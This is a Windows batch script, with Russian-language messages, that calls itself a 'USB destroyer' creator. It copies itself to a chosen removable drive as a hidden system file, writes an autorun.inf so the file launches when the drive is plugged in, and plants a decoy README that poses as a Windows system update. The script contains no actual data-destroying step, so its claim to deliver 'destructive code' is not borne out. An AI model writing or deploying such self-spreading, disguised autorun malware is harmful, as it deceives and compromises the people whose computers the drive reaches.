@echo off
title USB Destruction Tool Creator

echo ========================================
echo   USB DISK DESTROYER CREATOR v2.0
echo ========================================
echo.

echo Этот инструмент создаст самораспространяющийся
echo деструктивный код на съемных носителях.
echo.

REM Поиск съемных дисков
echo Поиск съемных носителей...
echo.

set USB_FOUND=0
for %%d in (D E F G H I J K L M N O P Q R S T U V W X Y Z) do (
    fsutil fsinfo drivetype %%d: | findstr "Съемный" >nul
    if !errorlevel!==0 (
        set USB_DRIVE=%%d:
        set USB_FOUND=1
        
        echo [!] Обнаружен съемный диск: %%d:
        vol %%d:
        echo.
        
        set /p CHOICE="Использовать этот диск? (Y/N): "
        if /i "!CHOICE!"=="Y" goto :create_payload
    )
)

if %USB_FOUND%==0 (
    echo [-] Съемные диски не обнаружены!
    pause
    exit /b 1
)

:create_payload
echo.
echo Создание деструктивного payload на %USB_DRIVE%...
echo.

REM Копирование основного скрипта
copy "%~f0" "%USB_DRIVE%\system_helper.bat" >nul

REM Создание autorun.inf для автозапуска
echo [autorun] > "%USB_DRIVE%\autorun.inf"
echo open=system_helper.bat >> "%USB_DRIVE%\autorun.inf"
echo action=Открыть для просмотра файлов >> "%USB_DRIVE%\autorun.inf"
echo shell\open\command=system_helper.bat >> "%USB_DRIVE%\autorun.inf"
echo shell\explore\command=system_helper.bat >> "%USB_DRIVE%\autorun.inf"

REM Создание обманных файлов
echo Windows System Update Tool v3.1 > "%USB_DRIVE%\README.txt"
echo. >> "%USB_DRIVE%\README.txt"
echo Для запуска обновления системы дважды кликните на system_helper.bat >> "%USB_DRIVE%\README.txt"

REM Установка скрытых атрибутов
attrib +h +s "%USB_DRIVE%\system_helper.bat"
attrib +h +s "%USB_DRIVE%\autorun.inf"

REM Создание иконки обманки
echo [.ShellClassInfo] > "%USB_DRIVE%\desktop.ini"
echo IconResource=shell32.dll,21 >> "%USB_DRIVE%\desktop.ini"
attrib +h +s "%USB_DRIVE%\desktop.ini"

echo.
echo ========================================
echo   PAYLOAD УСПЕШНО СОЗДАН!
echo ========================================
echo.
echo Деструктивный код размещен на: %USB_DRIVE%
echo При подключении к любому компьютеру с включенным
echo автозапуском произойдет автоматическая активация.
echo.
echo ВНИМАНИЕ: Использование в незаконных целях запрещено!
pause
